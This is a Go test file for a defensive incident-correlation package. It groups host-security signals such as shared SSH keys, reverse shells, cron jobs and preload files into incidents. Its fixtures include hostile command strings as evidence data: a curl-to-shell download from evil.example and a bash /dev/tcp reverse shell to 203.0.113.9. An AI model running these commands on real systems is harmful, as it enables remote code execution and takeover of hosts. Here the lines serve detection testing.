package incident

import (
	"fmt"
	"strings"
	"testing"
	"time"
)

var t0 = time.Date(2026, 12, 1, 10, 0, 0, 0, time.UTC)

func finding(target, check, sev string, at time.Duration, ev map[string]string) Signal {
	return Signal{Target: target, Source: "finding", Kind: check, Key: check + ":" + fmt.Sprint(ev), Title: check + " on " + target, Severity: sev, Technique: "T1059", Seen: t0.Add(at), Evidence: ev}
}

func change(target, kind, sev string, at time.Duration, ev map[string]string) Signal {
	return Signal{Target: target, Source: "change", Kind: kind, Key: kind + ":" + fmt.Sprint(ev), Title: "new " + kind, Severity: sev, Seen: t0.Add(at), Evidence: ev}
}

func TestClues(t *testing.T) {
	cases := []struct {
		s    Signal
		want []string
	}{
		{finding("a", "P5", "critical", 0, map[string]string{"exe": "/usr/bin/bash", "connection": "10.0.0.5:4242 -> 203.0.113.9:443 (ESTAB)", "cmdline": "bash -i"}),
			[]string{"address=203.0.113.9"}},
		{finding("a", "P1", "high", 0, map[string]string{"exe": "/tmp/.x (deleted)", "cmdline": "curl http://evil.example/x | sh"}),
			[]string{"file=/tmp/.x", "address=evil.example"}},
		{change("a", "sshkey", "medium", 0, map[string]string{"fingerprint": "SHA256:abc"}), []string{"ssh_key=SHA256:abc"}},
		{change("a", "cron", "medium", 0, map[string]string{"command": "/dev/shm/.k 127.0.0.1 198.51.100.7"}),
			[]string{"address=198.51.100.7", "file=/dev/shm/.k"}},
		{change("a", "file", "medium", 0, map[string]string{"path": "/etc/ld.so.preload", "sha256": strings.Repeat("ab", 32)}),
			[]string{"sha256=" + strings.Repeat("ab", 32)}},
		{change("a", "file", "medium", 0, map[string]string{"path": "/etc/x", "sha256": emptySHA}), nil},
		{change("a", "unit", "low", 0, map[string]string{"exec_start": "-/var/tmp/.u/run --x"}),
			[]string{"file=/var/tmp/.u/run"}},
		{change("a", "user", "medium", 0, map[string]string{"name": "support"}), []string{"account=support"}},
		{finding("a", "K1", "high", 0, map[string]string{"file": "/root/.ssh/authorized_keys", "exe": "/home/bob/.ssh/../miner"}),
			[]string{"program=/home/bob/.ssh/../miner"}},
		{finding("a", "K1", "high", 0, map[string]string{"file": "/home/bob/.cache/.k/x", "exe": "/srv/app/bin/run"}),
			[]string{"program=/srv/app/bin/run", "file=/home/bob/.cache/.k/x"}},
		{change("a", "sshkey", "medium", 0, map[string]string{"fingerprint": strings.Repeat("x", maxClue+1)}), nil},
	}
	for i, c := range cases {
		var got []string
		for _, cl := range Clues(c.s) {
			got = append(got, cl.Type+"="+cl.Value)
		}
		if fmt.Sprint(got) != fmt.Sprint(c.want) {
			t.Errorf("%d: got %v, want %v", i, got, c.want)
		}
	}
}

func TestBuild(t *testing.T) {
	key := map[string]string{"fingerprint": "SHA256:evil"}
	sigs := []Signal{
		// One attacker: the same key on three hosts, a reverse shell to the
		// same address from one of them and a cron job calling it on another.
		change("web-1", "sshkey", "medium", 0, key),
		change("web-2", "sshkey", "medium", time.Hour, key),
		change("db-1", "sshkey", "medium", 2*time.Hour, key),
		finding("db-1", "P5", "critical", 3*time.Hour, map[string]string{"exe": "/usr/bin/bash", "connection": "10.0.0.9:5000 -> 203.0.113.9:443 (ESTAB)"}),
		change("web-2", "cron", "medium", 4*time.Hour, map[string]string{"command": "bash -c 'bash -i >& /dev/tcp/203.0.113.9/443 0>&1'"}),
		// Unlinked, but on an involved host within a day: joins.
		finding("web-1", "F1", "high", 5*time.Hour, map[string]string{"file": "/etc/ld.so.preload"}),
		// Unlinked, on an involved host, but long after: stays out.
		finding("web-1", "F2", "high", 72*time.Hour, map[string]string{"file": "/etc/profile.d/x.sh"}),
		// Unlinked low change: never joins.
		change("web-1", "listener", "low", time.Hour, map[string]string{"port": "8080"}),
		// A package update: the same new service account on 40 hosts is all
		// low, so it is no incident.
	}
	for i := range 40 {
		sigs = append(sigs, change(fmt.Sprintf("h%02d", i), "user", "low", 0, map[string]string{"name": "_chrony", "shell": "/usr/sbin/nologin"}))
	}
	// Two linked alerts on one other host.
	sigs = append(sigs,
		finding("cache-1", "P1", "high", 0, map[string]string{"exe": "/dev/shm/.m (deleted)"}),
		change("cache-1", "cron", "medium", time.Minute, map[string]string{"command": "/dev/shm/.m"}),
	)

	incs, _ := Build(sigs, 0)
	if len(incs) != 2 {
		t.Fatalf("got %d incidents, want 2: %+v", len(incs), incs)
	}
	a := incs[0]
	if got := fmt.Sprint(a.Hosts); got != "[web-1 web-2 db-1]" {
		t.Errorf("hosts %s", got)
	}
	if len(a.Events) != 6 || a.Severity != "critical" {
		t.Errorf("events %d severity %s", len(a.Events), a.Severity)
	}
	if a.Title != "The same SSH key was added on 3 hosts" {
		t.Errorf("title %q", a.Title)
	}
	if a.Events[5].Kind != "F1" || len(a.Events[5].Clues) != 0 {
		t.Errorf("last event %+v", a.Events[5])
	}
	if len(a.Links) != 2 || a.Links[0].Type != ClueSSHKey || a.Links[1].Value != "203.0.113.9" || a.Links[1].Hosts != 2 {
		t.Errorf("links %+v", a.Links)
	}
	if !a.Start.Equal(t0) || !a.End.Equal(t0.Add(5*time.Hour)) {
		t.Errorf("span %v - %v", a.Start, a.End)
	}
	b := incs[1]
	if b.Title != "P1 on cache-1, and 1 more on cache-1" || len(b.Events) != 2 {
		t.Errorf("second %q %d", b.Title, len(b.Events))
	}
	// The ID follows the content, not the order.
	rev := append([]Signal(nil), sigs...)
	for i, j := 0, len(rev)-1; i < j; i, j = i+1, j-1 {
		rev[i], rev[j] = rev[j], rev[i]
	}
	if again, _ := Build(rev, 0); again[0].ID != a.ID || again[1].ID != b.ID {
		t.Error("IDs depend on input order")
	}
}

func TestBuildBounded(t *testing.T) {
	var sigs []Signal
	for i := range MaxEvents + 50 {
		sigs = append(sigs, change(fmt.Sprintf("h%d", i), "sshkey", "medium", time.Duration(i)*time.Second, map[string]string{"fingerprint": "SHA256:k"}))
	}
	incs, _ := Build(sigs, 0)
	if len(incs) != 1 || len(incs[0].Events) != MaxEvents || incs[0].Omitted != 50 || len(incs[0].Hosts) != MaxEvents+50 {
		t.Fatalf("%d incidents", len(incs))
	}
	if incs, common := Build(nil, 0); incs != nil || common != nil {
		t.Error("nil input")
	}
}

// A new account on most of a fleet is a rollout: it links nothing, and is
// reported instead.
func TestBuildWidespread(t *testing.T) {
	var sigs []Signal
	for i := range 20 {
		sigs = append(sigs, change(fmt.Sprintf("h%02d", i), "user", "medium", 0, map[string]string{"name": "deploy", "shell": "/bin/bash"}))
	}
	for _, h := range []string{"h01", "h02", "h03"} {
		sigs = append(sigs, finding(h, "P1", "high", 0, map[string]string{"exe": "/tmp/.x"}))
	}
	incs, common := Build(sigs, 20)
	if len(incs) != 1 || len(incs[0].Hosts) != 3 || len(incs[0].Events) != 3 {
		t.Fatalf("incidents %+v", incs)
	}
	if len(common) != 1 || common[0].Value != "deploy" || common[0].Hosts != 20 {
		t.Errorf("common %+v", common)
	}
	// In a small fleet every clue counts.
	if incs, common := Build(sigs, 9); len(incs) != 1 || len(incs[0].Hosts) != 20 || common != nil {
		t.Errorf("small fleet: %d incidents, %+v", len(incs), common)
	}
}

// What a first scan found was there before Driftkey looked: it links by
// clue but not by time, and alone it is no incident unless serious.
func TestBuildBaseline(t *testing.T) {
	base := func(s Signal) Signal { s.Baseline = true; return s }
	key := map[string]string{"fingerprint": "SHA256:admin"}
	sigs := []Signal{
		base(change("a", "sshkey", "medium", 0, key)),
		base(change("b", "sshkey", "medium", 0, key)),
	}
	if incs, _ := Build(sigs, 0); len(incs) != 0 {
		t.Fatalf("an admin key from the first scans is an incident: %+v", incs)
	}
	sigs = append(sigs,
		finding("a", "P5", "critical", time.Hour, map[string]string{"connection": "x -> 198.51.100.1:443 (ESTAB)"}),
		finding("b", "P5", "critical", time.Hour, map[string]string{"connection": "x -> 198.51.100.1:443 (ESTAB)"}),
		// Seen at the same time as the shell, but on the first scan of a.
		base(finding("a", "F1", "high", time.Hour, map[string]string{"file": "/etc/ld.so.preload"})),
	)
	incs, _ := Build(sigs, 0)
	if len(incs) != 1 || len(incs[0].Events) != 2 || !incs[0].Start.Equal(t0.Add(time.Hour)) {
		t.Fatalf("incidents %+v", incs)
	}
	// A serious finding from a first scan still starts one.
	sigs = []Signal{
		base(finding("a", "P1", "high", 0, map[string]string{"exe": "/tmp/.m"})),
		base(finding("b", "P1", "high", 0, map[string]string{"exe": "/tmp/.m"})),
	}
	if incs, _ := Build(sigs, 0); len(incs) != 1 || len(incs[0].Events) != 2 {
		t.Fatalf("serious first-scan findings: %+v", incs)
	}
}

// Two serious alerts on one host with nothing in common.
func TestBuildSeriousTogether(t *testing.T) {
	base := func(s Signal) Signal { s.Baseline = true; return s }
	sshd := finding("a", "S8", "critical", 0, map[string]string{"path": "/usr/sbin/sshd"})
	sshd.Key = "sshd"
	pam := finding("a", "S8", "high", time.Hour, map[string]string{"path": "/usr/lib/security/pam_unix.so"})
	pam.Key = "pam"
	late, medium, elsewhere, again := pam, pam, pam, sshd
	late.Seen = t0.Add(Window + time.Hour)
	medium.Severity = "medium"
	elsewhere.Target = "b"
	again.Seen = t0.Add(time.Hour)
	noCritical := sshd
	noCritical.Severity = "high"
	var fleet []Signal
	for i := range 12 {
		x, y := sshd, pam
		x.Target, y.Target = fmt.Sprintf("h%d", i), fmt.Sprintf("h%d", i)
		fleet = append(fleet, x, y)
	}
	for name, c := range map[string]struct {
		sigs  []Signal
		fleet int
		want  int
	}{
		"together":              {[]Signal{sshd, pam}, 1, 1},
		"first scan":            {[]Signal{base(sshd), base(pam)}, 1, 1},
		"first scan and later":  {[]Signal{base(sshd), pam}, 1, 0},
		"a day apart":           {[]Signal{sshd, late}, 1, 0},
		"only medium":           {[]Signal{sshd, medium}, 1, 0},
		"different hosts":       {[]Signal{sshd, elsewhere}, 2, 0},
		"one thing twice":       {[]Signal{sshd, again}, 1, 0},
		"none critical":         {[]Signal{noCritical, pam}, 1, 0},
		"the same on the fleet": {fleet, 12, 0},
	} {
		incs, _ := Build(c.sigs, c.fleet)
		if len(incs) != c.want {
			t.Errorf("%s: %d incidents, want %d", name, len(incs), c.want)
			continue
		}
		if c.want == 1 && (len(incs[0].Events) != 2 || incs[0].Severity != "critical" || incs[0].Title != "S8 on a, and 1 more on a") {
			t.Errorf("%s: %+v", name, incs[0])
		}
	}
}

func TestOneEventPerThing(t *testing.T) {
	at := time.Date(2026, 1, 1, 0, 0, 0, 0, time.UTC)
	det := Signal{Target: "a", Source: "finding", Kind: "S1", Key: "k1", ItemKind: "cron", ItemKey: "c1",
		Severity: "high", Seen: at, Evidence: map[string]string{"entries": "/tmp/x.sh"}}
	item := Signal{Target: "a", Source: "change", Kind: "cron", Key: "c1", ItemKind: "cron", ItemKey: "c1",
		Severity: "high", Seen: at, Evidence: map[string]string{"command": "/tmp/x.sh"}}
	// One thing on its own is an alert, not an incident.
	if incs, _ := Build([]Signal{det, item}, 1); len(incs) != 0 {
		t.Fatalf("one thing made %d incidents", len(incs))
	}
	other := Signal{Target: "a", Source: "change", Kind: "file", Key: "f", ItemKind: "file", ItemKey: "f",
		Severity: "medium", Seen: at, Evidence: map[string]string{"path": "/tmp/x.sh"}}
	incs, _ := Build([]Signal{det, item, other}, 1)
	if len(incs) != 1 || len(incs[0].Events) != 2 {
		t.Fatalf("incidents: %+v", incs)
	}
	var found bool
	for _, e := range incs[0].Events {
		if e.Source == "finding" {
			found = e.New && len(e.Clues) == 1
		}
	}
	if !found {
		t.Errorf("events: %+v", incs[0].Events)
	}
}

// The title is what a reader sees first, so it tells what happened.
func TestTitle(t *testing.T) {
	same := map[string]string{"sha256": strings.Repeat("ab", 32)}
	f := func(host, check, sev, title string, ev map[string]string) Signal {
		s := finding(host, check, sev, 0, ev)
		s.Title = title
		return s
	}
	long := strings.Repeat("\u00e9", 200)
	for want, sigs := range map[string][]Signal{
		"Guessed login, and 2 more on a":                       {f("a", "A1", "high", "New account", same), f("a", "L1", "high", "Guessed login", same), f("a", "S4", "medium", "New startup file", same)},
		"New account, and 1 more on a":                         {f("a", "A1", "high", "New account", same), f("a", "L1", "medium", "Odd login", same)},
		"Web shell, and 1 more on 2 hosts":                     {f("a", "S4", "high", "New startup file", same), f("b", "W1", "high", "Web shell", same)},
		strings.Repeat("\u00e9", 117) + "..., and 1 more on a": {f("a", "L1", "high", long, same), f("a", "A1", "high", "x", same)},
	} {
		incs, _ := Build(sigs, 0)
		if len(incs) != 1 || incs[0].Title != want {
			t.Errorf("want %q, got %+v", want, incs)
		}
	}
}
